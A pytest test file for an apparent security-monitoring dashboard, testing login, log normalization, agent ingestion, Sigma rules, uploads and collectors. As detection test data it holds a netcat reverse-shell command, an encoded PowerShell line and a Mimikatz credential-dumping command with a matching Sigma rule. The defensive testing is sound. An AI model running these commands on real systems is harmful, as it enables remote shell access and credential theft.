import io
import json
from datetime import datetime, timezone

import pytest

from attacktrace import create_app
from attacktrace.config import TestConfig
from attacktrace.extensions import db, socketio
from attacktrace.models import Agent, Alert, Event, Incident, User
from attacktrace.normalizer import normalize_event, parse_uploaded_file
from collectors.linux_collector import LinuxCollector


@pytest.fixture
def app():
    app = create_app(TestConfig)
    yield app
    with app.app_context():
        db.session.remove()
        db.drop_all()


@pytest.fixture
def client(app):
    return app.test_client()


def _setup_admin(client):
    resp = client.post(
        "/setup",
        data={
            "username": "socadmin",
            "email": "soc@example.com",
            "password": "StrongPassword123!",
            "confirm_password": "StrongPassword123!",
        },
        follow_redirects=True,
    )
    assert resp.status_code == 200
    return resp


def test_auth_setup_login_and_protected_routes(client):
    # Unauthenticated redirect to /setup before any user exists
    r = client.get("/", follow_redirects=False)
    assert r.status_code == 302
    assert "/setup" in r.headers["Location"]

    # Create first admin
    _setup_admin(client)

    # Logout and verify protected route redirects to /login
    client.post("/logout")
    r2 = client.get("/events", follow_redirects=False)
    assert r2.status_code == 302
    assert "/login" in r2.headers["Location"]

    # Bad password fails
    r_bad = client.post("/login", data={"username": "socadmin", "password": "wrong"}, follow_redirects=True)
    assert b"Invalid username or password" in r_bad.data

    # Good password succeeds
    r_ok = client.post("/login", data={"username": "socadmin", "password": "StrongPassword123!"}, follow_redirects=True)
    assert r_ok.status_code == 200
    assert b"SOC Overview" in r_ok.data


def test_normalization_and_malformed_handling():
    # Linux SSH failure line
    lin = normalize_event(
        "Dec 11 08:15:10 web-01 sshd[1234]: Failed password for invalid user alice from 203.0.113.55 port 44444 ssh2"
    )
    assert lin is not None
    assert lin["hostname"] == "web-01"
    assert lin["os_type"] == "linux"
    assert lin["username"] == "alice"
    assert lin["source_ip"] == "203.0.113.55"
    assert lin["event_category"] == "ssh_auth_failure"

    # Windows JSON event
    win = normalize_event({
        "EventID": 4625,
        "Computer": "WIN-01",
        "TargetUserName": "bob",
        "IpAddress": "198.51.100.12",
        "TimeCreated": "2026-12-11T08:20:00Z",
    })
    assert win is not None
    assert win["hostname"] == "WIN-01"
    assert win["event_category"] == "auth_failure"
    assert win["source_event_id"] == "4625"

    # Malformed / empty records handled safely
    assert normalize_event(None) is None
    assert normalize_event("   ") is None


def test_agent_registration_heartbeat_ingestion_and_dedup(app, client):
    _setup_admin(client)

    # Register Windows agent
    reg = client.post("/api/v1/agents", json={"name": "WinLab", "hostname": "WIN-LAB-01", "os_type": "windows"})
    assert reg.status_code == 201
    token = reg.get_json()["token"]
    assert token.startswith("at_")

    # Unauthorized ingest rejected
    unauth = client.post("/api/v1/ingest", json={"events": []})
    assert unauth.status_code == 401

    # Heartbeat accepted
    hb = client.post(
        "/api/v1/heartbeat",
        headers={"X-Agent-Token": token},
        json={"hostname": "WIN-LAB-01", "os_type": "windows", "configured_sources": ["Security"]},
    )
    assert hb.status_code == 200
    assert hb.get_json()["agent"]["status"] == "online"

    # Ingest events twice -> second time deduplicated
    payload = {
        "events": [
            {
                "event_uid": "evt-unique-001",
                "event_timestamp": "2026-12-11T08:00:00Z",
                "hostname": "WIN-LAB-01",
                "os_type": "windows",
                "username": "jdoe",
                "source_ip": "185.220.101.5",
                "source_event_id": "1",
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -EncodedCommand SQBFAFgA",
            }
        ]
    }
    res1 = client.post("/api/v1/ingest", headers={"X-Agent-Token": token}, json=payload)
    assert res1.status_code == 200
    assert res1.get_json()["ingested"] == 1
    assert res1.get_json()["alerts_triggered"] >= 1

    res2 = client.post("/api/v1/ingest", headers={"X-Agent-Token": token}, json=payload)
    assert res2.status_code == 200
    assert res2.get_json()["ingested"] == 0
    assert res2.get_json()["duplicates"] == 1


def test_detection_correlation_timeline_and_reports(app, client):
    _setup_admin(client)

    # Run built-in synthetic compromise scenario
    syn = client.post("/api/v1/synthetic/run", json={"scenario": "brute_force_and_compromise"})
    assert syn.status_code == 200
    data = syn.get_json()
    assert data["ingested"] == 10
    assert data["alerts_triggered"] >= 4
    assert len(data["incidents_updated"]) >= 1

    with app.app_context():
        events = Event.query.all()
        assert len(events) == 10
        assert all(e.is_synthetic for e in events)

        alerts = Alert.query.all()
        rule_uids = {a.rule_uid for a in alerts}
        # Expect AT-001 (failures), AT-003 (success after failures), AT-005 (new account), AT-006 (priv group), AT-008 (powershell)
        assert {"AT-001", "AT-003", "AT-005", "AT-006", "AT-008"}.issubset(rule_uids)

        inc = Incident.query.first()
        assert inc is not None
        inc_id = inc.id

    # Timeline endpoint returns observed events & Cytoscape elements
    tl = client.get(f"/api/v1/timeline?incident_id={inc_id}")
    assert tl.status_code == 200
    tl_json = tl.get_json()
    assert len(tl_json["timeline"]) >= 5
    assert len(tl_json["elements"]) >= 3

    # Update incident triage + analyst-approved response requires confirmation
    bad_resp = client.post(
        f"/api/v1/incidents/{inc_id}",
        json={"approved_response_action": "Isolate host", "analyst_confirmed": False},
    )
    assert bad_resp.status_code == 400

    good_resp = client.post(
        f"/api/v1/incidents/{inc_id}",
        json={
            "status": "Investigating",
            "severity": "critical",
            "note": "Confirmed multi-stage suspicious activity in lab.",
            "approved_response_action": "Review account auth history",
            "analyst_confirmed": True,
        },
    )
    assert good_resp.status_code == 200
    assert good_resp.get_json()["incident"]["status"] == "Investigating"

    # Download JSON and PDF reports
    rep_json = client.get(f"/api/v1/reports/{inc_id}.json")
    assert rep_json.status_code == 200
    parsed_rep = json.loads(rep_json.data.decode("utf-8"))
    assert parsed_rep["incident"]["status"] == "Investigating"

    rep_pdf = client.get(f"/api/v1/reports/{inc_id}.pdf")
    assert rep_pdf.status_code == 200
    assert rep_pdf.data.startswith(b"%PDF")


def test_configurable_threshold_and_sigma_rule(app, client):
    _setup_admin(client)
    # Import custom Sigma YAML rule
    sigma_yaml = """
title: Custom Mimikatz Command Indicator
id: SIGMA-TEST-001
level: critical
tags:
  - attack.t1059
detection:
  selection:
    CommandLine|contains: sekurlsa::logonpasswords
"""
    imp = client.post("/api/v1/rules/sigma", json={"sigma_yaml": sigma_yaml})
    assert imp.status_code == 201

    reg = client.post("/api/v1/agents", json={"name": "Win2", "hostname": "WIN-SIGMA", "os_type": "windows"})
    token = reg.get_json()["token"]
    res = client.post(
        "/api/v1/ingest",
        headers={"X-Agent-Token": token},
        json={
            "events": [{
                "event_uid": "sigma-hit-1",
                "hostname": "WIN-SIGMA",
                "os_type": "windows",
                "username": "attacker",
                "command_line": "mimikatz.exe privilege::debug sekurlsa::logonpasswords",
            }]
        },
    )
    assert res.status_code == 200
    assert res.get_json()["alerts_triggered"] >= 1


def test_file_upload_security_and_realtime_socketio(app, client):
    _setup_admin(client)

    # Connect Socket.IO test client using authenticated Flask session
    sio_client = socketio.test_client(app, flask_test_client=client)
    assert sio_client.is_connected()
    sio_client.get_received()  # clear initial connect stats

    # Reject disallowed file extension
    bad_up = client.post(
        "/api/v1/events/upload",
        data={"file": (io.BytesIO(b"test"), "malware.exe")},
        content_type="multipart/form-data",
    )
    assert bad_up.status_code == 400

    # Valid CSV upload triggers real-time Socket.IO events
    csv_bytes = (
        b"event_timestamp,hostname,os_type,username,source_ip,event_category,source_event_id,command_line,severity\n"
        b"2026-12-11T09:00:00Z,LIN-TEST,linux,root,198.51.100.77,ssh_auth_failure,sshd_failed,,medium\n"
        b"2026-12-11T09:00:05Z,LIN-TEST,linux,root,198.51.100.77,process_execution,1,nc -e /bin/sh 198.51.100.77 4444,high\n"
    )
    good_up = client.post(
        "/api/v1/events/upload",
        data={"file": (io.BytesIO(csv_bytes), "sample.csv")},
        content_type="multipart/form-data",
    )
    assert good_up.status_code == 200
    assert good_up.get_json()["ingested"] == 2

    received = sio_client.get_received()
    event_names = [pkt["name"] for pkt in received]
    assert "new_event" in event_names
    assert "new_alert" in event_names
    assert "dashboard_stats" in event_names
    sio_client.disconnect()


def test_linux_collector_offset_and_rotation(tmp_path):
    log_file = tmp_path / "auth.log"
    state_file = tmp_path / "state.json"
    queue_file = tmp_path / "queue.jsonl"

    log_file.write_text(
        "Dec 11 10:00:01 host1 sshd[101]: Failed password for admin from 203.0.113.9 port 2222 ssh2\n",
        encoding="utf-8",
    )

    posted_batches = []
    collector = LinuxCollector({
        "server_url": "http://127.0.0.1:5000",
        "agent_token": "at_dummy",
        "log_files": [str(log_file)],
        "state_file": str(state_file),
        "queue_file": str(queue_file),
    })
    collector._post_events = lambda evs, enqueue_on_fail=True: (posted_batches.append(evs), True)[1]

    # First read gets 1 line
    assert collector.run_once() == 1
    assert len(posted_batches) == 1

    # Second read with no new lines sends nothing
    assert collector.run_once() == 0

    # Simulate log truncation/rotation with a smaller new file
    log_file.write_text(
        "Dec 11 10:05:00 host1 sshd[102]: Accepted password for admin from 10.0.0.5 port 2223 ssh2\n",
        encoding="utf-8",
    )
    assert collector.run_once() == 1
    assert len(posted_batches) == 2


def test_all_11_web_pages_and_threat_intel(client):
    _setup_admin(client)
    # Trigger a synthetic scenario so pages have realistic data to render
    client.post("/api/v1/synthetic/run", json={"scenario": "linux_ssh_intrusion"})

    pages = [
        "/",
        "/events",
        "/alerts",
        "/incidents",
        "/incidents/1",
        "/timeline",
        "/sources",
        "/threat-intel",
        "/mitre",
        "/reports",
        "/settings",
    ]
    for path in pages:
        resp = client.get(path)
        assert resp.status_code == 200, f"Page {path} failed with {resp.status_code}"

    # Threat Intel private IP safety check (never leaves local server)
    ti_priv = client.post("/api/v1/threat-intel/lookup", json={"indicator": "192.168.1.50"})
    assert ti_priv.status_code == 200
    assert ti_priv.get_json()["results"][0]["provider"] == "Local RFC1918/Loopback Check"

    # Threat Intel public IP without API key gracefully returns Not Configured
    ti_pub = client.post("/api/v1/threat-intel/lookup", json={"indicator": "185.220.101.42"})
    assert ti_pub.status_code == 200
    assert ti_pub.get_json()["results"][0]["verdict"] == "API Key Not Set"


def test_open_access_mode_and_any_pc_live_features():
    class OpenTestConfig(TestConfig):
        AUTH_REQUIRED = False

    open_app = create_app(OpenTestConfig)
    c = open_app.test_client()

    # Anyone can open dashboard directly without login
    r = c.get("/")
    assert r.status_code == 200
    assert b"Open Access" in r.data

    # Browser live file watcher endpoint works
    bs = c.post("/api/v1/browser-stream", json={
        "filename": "app.log",
        "hostname": "VISITOR-PC",
        "lines": ["Dec 12 19:00:00 VISITOR-PC sshd[11]: Failed password for root from 198.51.100.55 port 22 ssh2"],
    })
    assert bs.status_code == 200
    assert bs.get_json()["ingested"] == 1

    # Quick-connect 1-liner & downloadable launcher/collector work
    qc = c.post("/api/v1/quick-connect", json={"os_type": "windows", "hostname": "ANY-PC"})
    assert qc.status_code == 201
    assert "at_" in qc.get_json()["token"]

    dl_col = c.get("/download/collector/windows.py")
    assert dl_col.status_code == 200
    assert b"WindowsCollector" in dl_col.data

    dl_bat = c.get("/download/launcher/windows")
    assert dl_bat.status_code == 200
    assert b"windows_collector.py" in dl_bat.data

    # Socket.IO connects immediately in open-access mode
    sio = socketio.test_client(open_app, flask_test_client=c)
    assert sio.is_connected()
    sio.disconnect()

    # Metrics endpoint reports 13 built-in + 17 Sigma rules = 30+ rules
    m = c.get("/api/v1/metrics")
    assert m.status_code == 200
    mj = m.get_json()
    assert mj["built_in_rules"] == 13
    assert mj["sigma_rules"] >= 17
    assert mj["total_rules"] >= 30
    with open_app.app_context():
        db.session.remove()
        db.drop_all()

